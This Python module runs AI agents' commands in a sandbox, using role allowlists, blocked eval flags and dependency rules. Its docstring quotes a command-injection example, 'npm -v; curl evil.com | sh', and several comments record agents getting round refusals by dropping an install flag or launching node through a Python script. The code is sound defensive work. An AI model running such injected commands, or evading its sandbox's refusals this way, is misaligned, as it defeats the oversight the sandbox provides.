"""Contained command execution for role agents.

Why this module is shaped the way it is
---------------------------------------
The previous implementation validated a command *string* against anchored-prefix
regexes and then handed the whole string to ``sh -c``. That cannot work: a
pattern like ``^npm\\s+.*`` matches ``npm -v; curl evil.com | sh``, and the
shell then runs both halves. Any prefix-based check on a string destined for a
shell is decoration, not a control.

So this module changes the shape of the problem rather than tightening the
pattern list:

1. **Commands are argv lists, never strings.** There is no shell, so shell
   metacharacters have no meaning and there is nothing to escape.
2. **The executable is matched exactly**, against a per-role set. Arguments are
   screened separately for the handful of forms that turn an allowed executable
   back into an arbitrary one (``python -c``, ``npm exec``, and friends).
3. **Execution is contained** - no network by default, bounded memory, CPU and
   process count, dropped capabilities, read-only root filesystem, non-root
   user - so a command that does get through has very little to work with.
4. **It fails closed.** If the container runtime is missing, this raises instead
   of falling back to host execution.
"""

from __future__ import annotations

import contextvars
from contextlib import contextmanager
import json
import logging
import os
import signal
import re
import shutil
import subprocess
import functools
import threading
import time
import tomllib
import uuid
from datetime import datetime, timezone
from pathlib import Path

from app.analysis.walk import files_under
from app.tools.bounded_output import HeadAndTail, read_into, run_through_bounded_pipes
from app.tools.repository import IGNORED_DIRECTORIES, NOT_SEARCHED_FOR_A_STAGE, pinned_project_directory
from typing import Any, Callable, Dict, Iterable, Iterator, Mapping, Sequence

logger = logging.getLogger(__name__)


#: How each package manager spells "add a named dependency", and how it spells
#: "but only for development".
#:
#: Keyed by the executable, one entry per manager the stack selector can
#: choose. Before this, the whole check read
#:
#:     if not any(m in words[0] for m in ("npm", "yarn", "pnpm")): return []
#:
#: so a brief reading "no external dependencies" was enforced for JavaScript
#: and silently unenforced for every other language. Measured on 2026-09-19
#: against the live guard: `pip install pytest`, `cargo add serde`,
#: `go get github.com/gin-gonic/gin`, `dotnet add package Newtonsoft.Json`,
#: `bundle add rspec` and `composer require phpunit/phpunit` were all allowed
#: through a constraint that refused `npm install express`.
#:
#: That is root-cause class H wearing class B's clothes: a rule defined over
#: one member of a set. The table is the rule; `TOOLCHAINS` is the set, and
#: `test_every_toolchain_with_a_package_manager_has_install_grammar` asserts
#: the two agree, so adding a language cannot silently reopen this.
#:
#: `subcommands` are the words that mean "add something not already declared".
#: A bare `npm install` or `pip install -r requirements.txt` installs what the
#: manifest already names and adds nothing, so neither is this.
#:
#: `dev_flags` decide whether a constraint on the shipped product applies at
#: all: a test-scoped dependency ships to nobody. Kept narrow on purpose - a
#: flag not listed here is treated as a production install, which is the safe
#: direction to be wrong in.
_INSTALL_GRAMMAR: dict[str, dict[str, frozenset[str]]] = {
    # JavaScript. `i` is npm's alias for install; `-D`/`--save-dev` is the
    # devDependencies scope `npm ci --omit=dev` never installs.
    "npm":      {"subcommands": frozenset({"install", "add", "i"}),
                 "dev_flags": frozenset({"-d", "--save-dev", "--dev", "--production=false", "--no-save"})},
    "yarn":     {"subcommands": frozenset({"add"}),
                 "dev_flags": frozenset({"-d", "--dev"})},
    "pnpm":     {"subcommands": frozenset({"add", "install", "i"}),
                 "dev_flags": frozenset({"-d", "--save-dev", "--dev"})},
    "bun":      {"subcommands": frozenset({"add", "install", "i"}),
                 "dev_flags": frozenset({"-d", "--dev", "--development"})},
    # Python. `pip` has no dev scope at all - a dev dependency is a separate
    # requirements file - so nothing here is exempt and that is correct.
    "pip":      {"subcommands": frozenset({"install"}), "dev_flags": frozenset()},
    "pip3":     {"subcommands": frozenset({"install"}), "dev_flags": frozenset()},
    "uv":       {"subcommands": frozenset({"add"}),
                 "dev_flags": frozenset({"--dev", "-d", "--group"})},
    "poetry":   {"subcommands": frozenset({"add"}),
                 "dev_flags": frozenset({"--dev", "-d", "--group"})},
    # Rust, Go, .NET.
    "cargo":    {"subcommands": frozenset({"add"}), "dev_flags": frozenset({"--dev"})},
    "go":       {"subcommands": frozenset({"get"}), "dev_flags": frozenset()},
    "dotnet":   {"subcommands": frozenset({"add"}), "dev_flags": frozenset()},
    # Ruby, PHP.
    "gem":      {"subcommands": frozenset({"install"}), "dev_flags": frozenset()},
    "bundle":   {"subcommands": frozenset({"add"}),
                 "dev_flags": frozenset({"--group", "--groups"})},
    "composer": {"subcommands": frozenset({"require"}), "dev_flags": frozenset({"--dev"})},
    # Dart and Flutter.
    "dart":     {"subcommands": frozenset({"add"}), "dev_flags": frozenset({"--dev"})},
    "flutter":  {"subcommands": frozenset({"add"}), "dev_flags": frozenset({"--dev"})},
    # Elixir. `mix deps.get` resolves what mix.exs already declares; only
    # `mix deps.add` names a new one, and not every version has it.
    "mix":      {"subcommands": frozenset({"deps.add"}), "dev_flags": frozenset()},
}

#: Words that appear where a package name would and are not one. Per manager
#: rather than global: `dotnet add package X` and `go get -u ./...` each carry
#: their own noise, and a global list would have to hold every manager's.
_NOT_A_PACKAGE_NAME: dict[str, frozenset[str]] = {
    "dotnet": frozenset({"package", "reference"}),
    "bundle": frozenset({"development", "test", "dev"}),
    "go": frozenset({"./...", "all"}),
    "uv": frozenset({"dev"}),
    "poetry": frozenset({"dev"}),
}

#: Arguments meaning "install from a manifest", which adds nothing new. `-r`
#: and `--requirement` for pip, `-f`/`--file` where a manager takes one.
_FROM_A_MANIFEST = frozenset({"-r", "--requirement", "--requirements"})


def _manager_of(command: Sequence[str]) -> str | None:
    """The package manager this command drives, by argv[0], or None.

    Matched on the basename exactly rather than by substring. The previous
    substring test (`if "npm" in words[0]`) also matched any path containing
    those three letters, which is the class of bug `validate_command` already
    fixed for executables.
    """
    if not command:
        return None
    program = os.path.basename(str(command[0]))
    # `python -m pip ...` drives pip as surely as `pip ...` does. Measured live:
    # `python3 -m pip install fastapi uvicorn[standard]` was refused twice as a
    # server it would start, because the install carve-out never saw pip.
    if re.fullmatch(r"python(?:3(?:\.\d+)?)?", program) and len(command) > 2 and str(command[1]) == "-m":
        return os.path.basename(str(command[2])) or None
    return program or None


def _a_package_this_command_would_add(command: Sequence[str]) -> list[str]:
    """The package names an install command would add, or [].

    A bare `npm install`, a `pip install -r requirements.txt` and a
    `mix deps.get` all install what the manifest already declares and add
    nothing, so none of them is this. Only a named package is.

    Technology-agnostic by table: see `_INSTALL_GRAMMAR`.
    """
    manager = _manager_of(command)
    grammar = _INSTALL_GRAMMAR.get(manager or "")
    if grammar is None:
        return []
    words = [str(word) for word in command]
    # The subcommand is near the front; anything further in is an argument.
    if not any(word in grammar["subcommands"] for word in words[1:4]):
        return []
    if any(word in _FROM_A_MANIFEST for word in words):
        return []
    noise = _NOT_A_PACKAGE_NAME.get(manager or "", frozenset())
    named = [
        word
        for index, word in enumerate(words[1:], start=1)
        if not word.startswith("-")
        and word not in grammar["subcommands"]
        and word not in noise
        and word != manager
        # The value of a flag that says where, not what. One run's
        # `npm --prefix simple-to-do-list-app install` installs what the
        # manifest declares, and was refused as adding a package named after
        # the project's own directory.
        and words[index - 1] not in _FLAGS_THAT_NAME_A_PLACE
    ]
    return named


#: Flags whose next word is a directory, a file or a registry, never a package.
_FLAGS_THAT_NAME_A_PLACE = frozenset({
    "--prefix", "-C", "--cwd", "--dir", "--directory", "--root", "--project",
    "--manifest-path", "--path", "--target", "--target-dir", "--workspace",
    "--filter", "--registry", "--index-url", "--extra-index-url", "--cache",
    "--cache-dir", "--userconfig", "--globalconfig", "--config", "--python",
})


#: Subcommands that fetch what a manifest already declares, beside the ones in
#: `_INSTALL_GRAMMAR` that add something new. Both need the registry.
_RESOLVE_SUBCOMMANDS: dict[str, frozenset[str]] = {
    "npm": frozenset({"ci"}),
    "yarn": frozenset({"install"}),
    "pip": frozenset({"download"}),
    "pip3": frozenset({"download"}),
    "uv": frozenset({"sync", "pip"}),
    "poetry": frozenset({"install"}),
    # `update` and `generate-lockfile` resolve the manifest against the registry to write the lock file. Measured
    # across stored runs: 11 of them, sent with no category, ran without a network and could not reach crates.io.
    "cargo": frozenset({"fetch", "update", "generate-lockfile"}),
    "dotnet": frozenset({"restore"}),
    "bundle": frozenset({"install"}),
    "composer": frozenset({"install"}),
    "dart": frozenset({"pub"}),
    "flutter": frozenset({"pub"}),
    "mix": frozenset({"deps.get"}),
}


def _fetches_dependencies(command: Sequence[str]) -> bool:
    """Whether this command downloads packages through a package manager.

    Such a command belongs in the `install` category whatever the caller
    sent: that is the category with the registry and the time to use it.
    Measured on one run: `npm i -D jest` arrived with no category, ran under
    the 120-second default instead of the install limit, and timed out - to
    advice about servers, watchers and browser test suites, none of which it
    was.
    """
    manager = _manager_of(command)
    if not manager:
        return False
    words = [str(word).lower() for word in command[1:]]
    if not words:
        return False
    first = next((word for word in words if not word.startswith("-")), "")
    grammar = _INSTALL_GRAMMAR.get(manager)
    if grammar is not None and first in grammar["subcommands"]:
        return True
    if first in _RESOLVE_SUBCOMMANDS.get(manager, frozenset()):
        return True
    # `go mod download` and `go mod tidy` - the resolve steps that are two words.
    return manager == "go" and words[:1] == ["mod"] and words[1:2] in (["download"], ["tidy"])


def _runs_tests(command: Sequence[str]) -> bool:
    """Whether this command runs a test suite, in any language.

    Such a command belongs in the `test` category whatever the caller sent,
    as an install belongs in `install`. Measured on one run:
    `npm test` arrived with no category, ran under the 120-second default,
    and timed out - its end-to-end half alone took 144 seconds when the stage
    ran it again as `npm run test:e2e` with `category: "test"`.

    Recognised by shape, not by a list of tools: a `test` subcommand or a
    `test:*` script among the first few words (`npm test`, `npm run test:e2e`,
    `go test`, `cargo test`, `npx playwright test`, `dotnet test`, `node --test`), a program
    named for testing (`pytest`, `phpunit`), or `python -m pytest|unittest`.
    """
    words = [Path(str(word)).name.lower() for word in command[:4]]
    if not words:
        return False
    if any(word in ("test", "--test") or word.startswith(("test:", "test-")) for word in words[1:]):
        return True
    if ("test" in words[0] or words[0].endswith("unit")) and not words[0].startswith("-"):
        return True
    return len(words) >= 3 and words[1] == "-m" and words[2] in ("pytest", "unittest")


def _is_a_test_only_install(command: Sequence[str]) -> bool:
    """Whether this install puts its packages somewhere the product does not ship.

    `npm install -D @playwright/test` writes to `devDependencies`, which
    `npm ci --omit=dev` never installs and the user never receives. A brief
    forbidding dependencies constrains the product, not the machine that builds
    it - see `app.agents.testing_dependency_rule` - so a test-scoped install
    breaks no constraint the brief states.

    A bare `npm install <pkg>` writes to `dependencies` and IS the product's,
    so it is still refused as before.

    Per manager, because the flag differs and a global list would exempt
    `--dev` for a manager that has no dev scope. `pip` genuinely has none, so
    no `pip install` is ever exempt - which is right, not an omission.

    `--group`-style flags are only a dev scope when the group they name is a
    development one; `poetry add --group runtime x` ships.
    """
    manager = _manager_of(command)
    grammar = _INSTALL_GRAMMAR.get(manager or "")
    if grammar is None:
        return False
    words = [str(word).lower() for word in command]
    for index, word in enumerate(words):
        if word not in grammar["dev_flags"]:
            continue
        if word in ("--group", "--groups"):
            following = words[index + 1] if index + 1 < len(words) else ""
            if following not in _DEVELOPMENT_GROUPS:
                continue
        return True
    return False


#: Group names that mean "not shipped", for the managers that scope by group.
_DEVELOPMENT_GROUPS = frozenset({"dev", "development", "test", "testing"})


def _the_brief_forbids_installing_anything(repo_root: str) -> str:
    """The brief's own words ruling dependencies out, or "".

    Read from the workspace rather than passed in: the sandbox is below the
    agent layer and is handed a repository, not a brief. The intake document
    is where the constraint lands - one run's `docs/product_intake.md`
    carries "No external dependencies beyond basic HTML/CSS/JS" twice.

    A line counts when it states the constraint - in a section headed
    constraints, or opening with the phrase - not when the phrase sits inside
    a sentence about something else: measured on a gate run, the stack
    selector's rationale said SQLite "suits this single-user workload with no
    external dependencies" - no database server - and every install of the
    product was refused, the `pip install -e .` that would have installed its
    declared packages among them.
    """
    try:
        from app.agents.brief_constraints import _FORBIDS_DEPENDENCIES

        for name in ("product_intake.md", "technology_stack.md"):
            document = Path(repo_root) / "docs" / name
            if not document.is_file():
                continue
            in_constraints = False
            for line in document.read_text(encoding="utf-8", errors="replace").splitlines():
                if line.startswith("#"):
                    in_constraints = "constraint" in line.lower()
                    continue
                statement = line.strip().lstrip("-*0123456789. ").strip()
                lower = statement.lower()
                if not any(phrase in lower for phrase in _FORBIDS_DEPENDENCIES):
                    continue
                if in_constraints or any(lower.startswith(phrase) for phrase in _FORBIDS_DEPENDENCIES):
                    return statement
    except Exception:  # noqa: BLE001 - a constraint that cannot be read is not enforced
        return ""
    return ""


#: What to do without an install, and the test-only exception, in each ecosystem's own words.
_WITHOUT_AN_INSTALL = {
    "node": ("Node's own `node:test` and `node:assert` need no install, and logic written as functions "
             "that take their inputs as arguments can be tested without a DOM at all. A test suite is a "
             "different matter: `npm i -D <pkg>` puts it in `devDependencies`, which is not shipped and "
             "breaks no constraint in the brief."),
    "python": ("Python's own `unittest` and the standard library need no install, and logic written as "
               "functions that take their inputs as arguments can be tested without the service running. "
               "A test suite is a different matter: a line in `requirements-dev.txt` is not shipped and "
               "breaks no constraint in the brief, and `pytest` itself may be installed into a `.venv` "
               "of the project."),
}

#: The test tools of a manager with no test scope of its own, per manager. The flag that says "not shipped" does not
#: exist for these (`_is_a_test_only_install`), so the package's name is all that says it. Measured on one run on a
#: brief with no dependencies and no pack: `pip install pytest` was refused about seven times, in every spelling, and
#: QA wrote its own wrapper to find a runner. Names of tools only: a library the product could import is still refused.
_TEST_TOOLS_OF_A_MANAGER_WITH_NO_TEST_SCOPE = {
    manager: re.compile(r"pytest(-[a-z0-9_.-]+)?|coverage|hypothesis") for manager in ("pip", "pip3")
}

#: Where such a test tool goes, per manager: the command that makes a place every later command can find it.
_WHERE_A_TEST_TOOL_GOES = {
    manager: (
        "`{packages}` is a test tool and ships to nobody, so the brief's rule on dependencies does not reach it. Do not "
        "install it with this `pip`, though: it is not the `pip` of the `python3` the commands here run, so nothing "
        "would find what it installs. In the project's folder run `python3 -m venv .venv`, then "
        "`.venv/bin/pip install {packages}` as category \"install\", then run the tests with `.venv/bin/pytest`."
    ) for manager in ("pip", "pip3")
}


def _the_ecosystem_of(command: Sequence[str]) -> str:
    """`python` for a pip install, `node` otherwise."""
    names = {Path(str(part)).name for part in command}
    return "python" if names & {"pip", "pip3", "python", "python3", "uv", "poetry"} else "node"


def _only_test_tools(command: Sequence[str], packages: Sequence[str]) -> bool:
    """Whether every package named is a test tool of a manager that has no test scope to say so."""
    tools = _TEST_TOOLS_OF_A_MANAGER_WITH_NO_TEST_SCOPE.get(_manager_of(command) or "")
    return tools is not None and bool(packages) and all(
        tools.fullmatch(re.split(r"[=<>!~\[;@ ]", str(package), maxsplit=1)[0].lower()) for package in packages
    )


def _a_test_tool_install_nothing_would_find(command: Sequence[str], packages: Sequence[str], repo_root: str) -> str:
    """How to install this test tool so it can be run, when this command would put it out of reach; else "".

    A `pip` named by a path into the workspace is the workspace's own, and a project's virtualenv is at the front
    of every command's PATH (`_child_environment`), so a bare one is that virtualenv's when there is one.
    """
    program = str(command[0])
    if (os.sep in program and not os.path.isabs(program)) or _the_project_virtualenv(repo_root):
        return ""
    words = _WHERE_A_TEST_TOOL_GOES.get(_manager_of(command) or "")
    return words.format(packages=" ".join(str(package) for package in packages)) if words else ""


def _a_path_in_the_workspace(package: str, repo_root: str) -> bool:
    """Whether an install's package is a directory or file of the workspace, named by its path."""
    spec = package[5:] if package.startswith("file:") else package
    if not spec or not package.startswith("file:") and re.match(r"^[A-Za-z][\w.-]*(?:\[|[=<>!~;@ ]|$)", spec) and not spec.endswith("/") and spec not in (".", ".."):
        # A bare name is a package on the index, whatever directory shares it.
        return False
    try:
        root = Path(repo_root).resolve()
        target = (root / spec).resolve()
        return target.exists() and (target == root or root in target.parents)
    except (OSError, ValueError):
        return False


def _refuse_an_install_the_brief_rules_out(
    command: Sequence[str], repo_root: str
) -> str:
    """Why this install contradicts the brief, or "".

    The testing role's own description already says not to introduce a runner
    the stack did not choose, and to "verify with what the runtime already
    provides" where the stack names none. One run read that and ran
    `npm install jsdom`, then `npm install jest`. Six of the twenty-six
    recorded runs install a named package this way - jsdom four times, jest,
    and jest-environment-jsdom - against briefs that rule dependencies out.

    Every check that reports the dependency reports it downstream of this
    command: `what_the_brief_forbids_that_is_there` at a milestone review,
    the module-system findings a sprint later. This is where it enters.

    A refusal, not a note, on the escalation the codebase has settled twice:
    the instruction is already in the prompt, in the role's own words, and is
    being ignored.

    Not every install is the product's. A test-scoped one - `npm i -D` - lands
    in `devDependencies`, which ships to nobody, so the constraint on the
    shipped product has nothing to say about it and it is allowed through.
    Measured on one run: `specialist_ui_ux_0` needed `@playwright/test`
    for the only suite that can exercise a real DOM, this refusal blocked it,
    and the model installed the package *without* the flag to get past the
    refusal - leaving it in `node_modules` and absent from `package.json`,
    which the milestone reviewer then filed as a blocking defect from the other
    direction. The constraint was never aimed at the test suite; refusing its
    install made the product worse and the review wrong.
    """
    # The workspace's own project, installed by its path (`pip install -e .`), adds no dependency: measured on two
    # runs in a row, a suite writer's `pip install -e . pytest` was refused under "no third-party dependencies".
    packages = [p for p in _a_package_this_command_would_add(command) if not _a_path_in_the_workspace(str(p), repo_root)]
    if not packages:
        return ""
    if _is_a_test_only_install(command):
        # The rule is stated in the prompt and this is the install it asks for.
        # Recording it as a risk or refusing it is the constraint applied to
        # the wrong thing.
        return ""
    if _only_test_tools(command, packages):
        return _a_test_tool_install_nothing_would_find(command, packages, repo_root)
    constraint = _the_brief_forbids_installing_anything(repo_root)
    if not constraint:
        return ""
    return (
        f"Refusing to install {', '.join(packages[:4])}: the brief rules that "
        f'out in its own words - "{constraint}". Installing it does not make '
        "the product the brief describes, and every later stage would have to "
        "carry it or take it back out. "
        + _WITHOUT_AN_INSTALL.get(_the_ecosystem_of(command), _WITHOUT_AN_INSTALL["node"])
        + " If the product genuinely cannot be built within the constraint, say "
        "so as a blocker in your report rather than installing past it."
    )


class SandboxUnavailable(RuntimeError):
    """The container runtime needed to isolate execution is not usable."""


class CommandNotAllowed(ValueError):
    """The requested command is not permitted for this role."""


# Executables each role may invoke, matched exactly against argv[0].
ROLE_EXECUTABLES: dict[str, frozenset[str]] = {
    # `make` is added across build-capable roles: a Makefile is the entry point
    # for a large share of real projects, and without it those cannot be built
    # at all. It executes only what the repository's own Makefile contains,
    # which the agent wrote through the gated write tool.
    # Keyed by the name the sandbox is actually called with -
    # `f"{role}_specialist"` for each `SpecialistRole`. This read
    # `ui_specialist` while the role is `ui_ux`, so the key matched nothing and
    # the frontend specialist silently ran with the common set alone: on
    # one run it was refused `node` eight times while building a web page.
    # `test_every_specialist_role_has_an_allowlist` now pins the correspondence.
    "ui_ux_specialist": frozenset({
        "npm", "npx", "node", "yarn", "pnpm", "make", "python3", "jest", "vitest", "tsc",
        # See TOOLCHAINS: the rule that governs this role's own work names
        # Playwright as mandatory, and the role could not name it back.
        "playwright",
    }),
    # `node` belongs here for the same reason `npx` already did: a JavaScript
    # backend's entry point is `node server.js`, and without it the role that
    # wrote the file cannot run it. On one run the backend specialist was
    # refused `node -e "require('./todo-app/script.js').initTodoApp()"` - a
    # smoke test of code it had just written - while `npx` (which can run any
    # package at all) was permitted.
    "backend_specialist": frozenset({
        "python", "python3", "pip", "pip3", "pytest", "cargo", "go", "uv", "make",
        "npm", "npx", "node", "yarn", "pnpm",
    }),
    # A migration is a script, and the role that writes one has to run it.
    #
    # The JavaScript runtime is here for the fourth time this mistake has been
    # made, and this was the only code-writing role still without it - even
    # `documentation_specialist`, which writes prose, had `node`. The stack is
    # chosen per run, so "database" does not mean SQL: on a browser-storage
    # brief the persistence layer *is* JavaScript, and on one run this
    # role wrote `app.js`, `app.test.mjs` and a `package.json`, then could not
    # run any of them.
    #
    # Withholding it bought nothing, exactly as it bought nothing for
    # `testing_specialist` on one run. Refused `node --test`, the agent
    # tried `python3 -c "subprocess.run(['node', ...])"` (refused), then wrote
    # `run-tests.py` to subprocess-launch node - which was permitted and ran.
    # What the refusal actually bought was 145 events of thrashing and
    # attempts like `python3 app.test.mjs`, and
    # `exec(open('app.test.mjs').read().replace('export {', '// export {'))` -
    # running JavaScript through the Python interpreter.
    "database_specialist": frozenset({
        "prisma", "psql", "alembic", "python", "python3", "make",
        "node", "npm", "npx",
    }),
    # Test runners as well as package managers. The role whose entire job is
    # running tests could run `pytest` and no JavaScript runner at all - on a
    # brief that is explicitly HTML/CSS/JavaScript. Worse, the refusal bought
    # nothing: `npx` was already permitted, so `npx jest` ran jest anyway. What
    # it did buy, on one run, was the agent reasoning "We cannot run jest
    # because not allowed... we can set package.json test script and run npm
    # test" - writing a manifest at the workspace root, which is the collision
    # that cost the previous run three remediation rounds.
    #
    # These are test runners, not shells. `_FORBIDDEN_ARGS` still blocks the
    # argument forms that turn an interpreter back into a general one.
    "testing_specialist": frozenset({
        "pytest", "python", "python3", "npm", "npx", "yarn", "pnpm", "go", "cargo", "make",
        "jest", "mocha", "vitest", "jasmine", "karma", "tsc", "playwright",
        # The role whose job is running tests must be able to run a test script.
        # Measured on one run: the testing specialist wrote a plain
        # `test-harness.js`, found `node` missing, and reasoned that it had
        # `npx` available - running it as `npx node test-harness.js`. That works
        # by accident, and `npx` can execute any package at all, so withholding
        # `node` bought no safety and cost a turn.
        "node",
        # `python -m pip install` was already permitted, so a bare `pip` adds nothing it could not do. Measured on one
        # run: the setup declared `.venv/bin/pip install`, the harness proves a setup and reinstalls as this role, and
        # both setup attempts ended unproven on that refusal.
        "pip", "pip3",
    }),
    # Writes prose, and checks it against the code it documents.
    "documentation_specialist": frozenset({"python3", "node", "npx"}),
    # Audits what the other roles built: it has to be able to run the project
    # to test it. Refused `node` and `python3` on one run while auditing a
    # JavaScript application.
    "security_reliability_specialist": frozenset({
        "python", "python3", "pip", "pip3", "pytest", "node", "npm", "npx", "make",
    }),
    "principal_architect": frozenset({"npx", "npm", "django-admin"}),
}

# Available to every role. Deliberately excludes `rm`, `mv` and `cp`: the write
# tool is the only sanctioned mutation path, and a destructive filesystem verb
# adds no capability an agent legitimately needs.
COMMON_EXECUTABLES = frozenset({
    "ls", "cat", "echo", "mkdir", "touch", "git", "pwd", "find", "head", "tail", "wc",
    # Read-only inspection. Neither can modify a file or execute anything, and
    # both are what an agent reaches for by reflex: `grep` was the single most
    # refused command on one run (17 of 43 refusals), and every refusal
    # cost a model call to learn something the allowlist could have allowed.
    "grep", "which",
})

# Argument forms that would turn an allowed interpreter back into a general one.
#
# `TOOLCHAINS` pins seventeen languages and the inline-eval half of this table
# covered two of them. Measured 2026-09-27 by calling `validate_command` once
# per toolchain with the stack marker set to that language: `node -e` and
# `python3 -c` were refused, and `ruby -e`, `php -r`, `elixir -e`, `scala -e`,
# `rake -e`, `mix run -e` and `gradle -I` were all permitted. The policy was
# never JavaScript-and-Python-only; only its enforcement was.
#
# `go run .` and `cargo run` stay permitted deliberately. They compile and run
# the project in front of them, which is a build step, not code in an argument.
#
# `bundle exec`, `poetry run`, `uv run` and `composer exec` were added here in
# the same pass and then taken back out, which is worth recording because the
# argument for them looks sound. They run a program the allowlist never cleared,
# exactly as the `npm exec` entry below does - but blocking `npm exec` never
# closed that hole, because `npx <anything>` is permitted and does the same
# thing. So refusing the others would not have made the boundary tighter; it
# would only have made every non-JavaScript language stricter than JavaScript.
# It also took away ordinary work with no replacement: `bundle exec rspec`,
# `bundle exec rake db:migrate` and `poetry run pytest` are how a Ruby or Python
# project reaches the tools inside its own bundle or virtualenv.
# `test_a_real_build_step_still_runs` pins them.
_FORBIDDEN_ARGS: dict[str, frozenset[str]] = {
    "python": frozenset({"-c"}),
    "python3": frozenset({"-c"}),
    "node": frozenset({"-e", "--eval", "-p", "--print"}),
    "npm": frozenset({"exec"}),
    "npx": frozenset({"-c", "--call"}),
    "yarn": frozenset({"exec"}),
    "pnpm": frozenset({"exec"}),
    "git": frozenset({"-c", "--exec-path", "--upload-pack", "--receive-pack"}),
    # -f/--file would run a makefile from anywhere; --eval injects rules on the
    # command line. Both turn `make` into a general interpreter pointed at
    # something the workspace does not contain.
    "make": frozenset({"-f", "--file", "--makefile", "--eval", "-e"}),
    # `-e` means "here is the program" to every interpreter that has it, so the
    # same refusal applies for the same reason. A flag a given interpreter does
    # not actually accept costs nothing to list: the only command it can refuse
    # is one that was trying to evaluate a snippet anyway.
    "ruby": frozenset({"-e"}),
    "php": frozenset({"-r", "-a"}),
    "elixir": frozenset({"-e", "--eval"}),
    "scala": frozenset({"-e"}),
    "rake": frozenset({"-e", "--execute"}),
    "mix": frozenset({"-e", "--eval"}),
    # An injected or redirected build script, exactly as `make -f` is. `gradle
    # test` and `gradle build` are untouched; only "use this build file instead"
    # is refused.
    "gradle": frozenset({"-I", "--init-script", "-b", "--build-file"}),
}

#: Why each program's arguments above are refused, which decides what the
#: refusal tells the agent to do instead. Advice that does not fit the command
#: is worse than none: "put the code in a file" is the right answer for
#: `ruby -e` and nonsense for `bundle exec rspec`, whose answer is "run
#: `rspec`". Keyed by program so a new entry above cannot silently inherit
#: advice meant for a different shape; pinned by
#: `test_every_refused_argument_says_what_to_do_instead`.
_WHY_THE_ARGUMENT_IS_REFUSED: dict[str, str] = {
    "python": "eval",
    "python3": "eval",
    "node": "eval",
    "ruby": "eval",
    "php": "eval",
    "elixir": "eval",
    "scala": "eval",
    "rake": "eval",
    "mix": "eval",
    # `make` holds both shapes - `-f` redirects the build, `--eval` supplies a
    # rule inline - and the build-file answer covers each of them.
    "make": "foreign_build_file",
    "npm": "any_program",
    "npx": "any_program",
    "yarn": "any_program",
    "pnpm": "any_program",
    "gradle": "foreign_build_file",
    "git": "reconfigures_the_tool",
}

#: How code an "eval" flag above carries runs from a file instead, per program
#: and flag: the file's suffix and what the file holds, `{code}` being the code
#: as given. The command tool saves the code under that name in the project
#: and runs the program on the file (`agent_toolkit._code_on_the_command_line_as_a_file`),
#: so every interpreter refused here gets the same answer. A program missing
#: from this table keeps the refusal: `rake -e` and `mix -e` run code beside a
#: build, and a file is not the same command.
CODE_AS_A_FILE: dict[str, dict[str, tuple[str, str]]] = {
    "python": {"-c": (".py", "{code}")},
    "python3": {"-c": (".py", "{code}")},
    # `.cjs`, so `require` works whatever the package's module type.
    "node": {
        "-e": (".cjs", "{code}"), "--eval": (".cjs", "{code}"),
        "-p": (".cjs", "console.log(eval({code_json}));"), "--print": (".cjs", "console.log(eval({code_json}));"),
    },
    "ruby": {"-e": (".rb", "{code}")},
    # A file is read as markup until `<?php`; `-r` takes code without it.
    "php": {"-r": (".php", "<?php\n{code}")},
    "elixir": {"-e": (".exs", "{code}"), "--eval": (".exs", "{code}")},
    "scala": {"-e": (".sc", "{code}")},
}

_ALLOWED_PYTHON_MODULES = frozenset({"venv", "pip", "pytest", "unittest"})
"""Modules `python -m` may run.

`-m` was refused outright, which is too blunt: it is also the standard way to
do ordinary Python work, and blocking it left an agent unable to create a
virtualenv, install anything, or run a test suite. Refusing it did not even buy
much - `pip` and `pytest` are permitted as executables already, so `python -m pip`
grants nothing `pip` does not.

`-c` stays refused, because that genuinely is "here is a program, run it". So
is everything not named above - `http.server`, for one, would publish the
workspace on the network, which is an escape hatch rather than a build step.
"""


def _max_output_size() -> int:
    """Per-command output cap, in bytes.

    An iterative specialist accumulates one of these per command, and compaction
    keeps the most recent messages *untouched* - so this cap multiplied by the
    protected tail is a floor on context that compaction cannot reduce. Held
    independent of the window, that product is what killed a specialist stage:
    a 50 KB cap across a 20-message tail is ~123k tokens of untouchable context.

    Derived from the window instead, so the two cannot drift apart. The full
    output is still on disk and reachable via `read_command_output`; this bounds
    what enters the conversation, not what is kept.
    """
    from app.agents.context_budget import ContextBudget

    return ContextBudget.resolve().tool_output_bytes


MAX_OUTPUT_SIZE = _max_output_size()

#: `start` is the harness's own short start of the product, to read what it writes (`acceptance.start_output`): a
#: service never exits by itself, so this limit is what ends it.
#: `dry-run` is the harness's own run of a locked suite's specs with the product stood in for (`acceptance.spec_dry_run`).
TIMEOUTS = {"install": 300, "build": 180, "test": 300, "default": 120, "probe": 60, "start": 20, "dry-run": 30}

#: How much longer than the JavaScript baseline each toolchain needs.
#:
#: The table above was measured on npm and applied to everything. A `cargo
#: build` of a dependency tree, a Gradle build, a `dotnet restore` or a first
#: `go build` of a module routinely exceed 180 seconds on a cold cache, and
#: the timeout then reports "Command timed out" for a build that was working -
#: which sends the agent to shrink the build rather than wait for it.
#:
#: Scaled rather than tabulated per (stack, category): the shape of the
#: difference is "this toolchain compiles", not "this toolchain's install is
#: slow and its test is fast", and one number per toolchain is one thing to
#: get wrong instead of four.
#:
#: These are ratios, not measurements - the harness does not yet have enough
#: recorded durations per language to derive them. `_record_execution` now
#: stores `duration_seconds` so that it will, and so B3's measured version
#: (p95 of successful runs, doubled) can replace this table with evidence.
#: Until then a generous ratio costs a slow run its patience and a tight one
#: costs it the build.
TOOLCHAIN_TIMEOUT_SCALE: dict[str, float] = {
    "rust": 4.0,       # cargo builds the dependency tree from source
    "java": 3.0,       # maven/gradle resolve and compile
    "kotlin": 3.0,
    "swift": 3.0,
    "csharp": 2.5,     # dotnet restore then build
    "dart": 2.0,       # flutter pub get is large
    "scala": 4.0,
    "cpp": 3.0,
    "c": 2.0,
    "go": 1.5,         # fast, but a cold module cache is not
    "elixir": 1.5,
    "python": 1.0,
    "ruby": 1.5,       # native gem extensions compile
    "php": 1.0,
    "javascript": 1.0,
    "typescript": 1.0,
}

#: No command waits longer than this, whatever the scale works out to. A
#: command that has not finished in fifteen minutes is not slow, it is stuck,
#: and the timeout is the only thing that will ever end it.
MAX_TIMEOUT_SECONDS = 900


def timeout_for(category: str, repo_root: str | Path | None = None) -> int:
    """Seconds this command may run, given the category and the run's stack.

    Never raises: an unreadable pin yields the unscaled baseline, which is
    exactly the behaviour before this existed.
    """
    base = TIMEOUTS.get(category, TIMEOUTS["default"])
    try:
        pinned = project_stack(repo_root)
    except Exception:  # noqa: BLE001 - a timeout must not fail the command
        pinned = None
    # The slowest toolchain in the stack decides. A Rust backend with a
    # TypeScript frontend builds at Rust's pace.
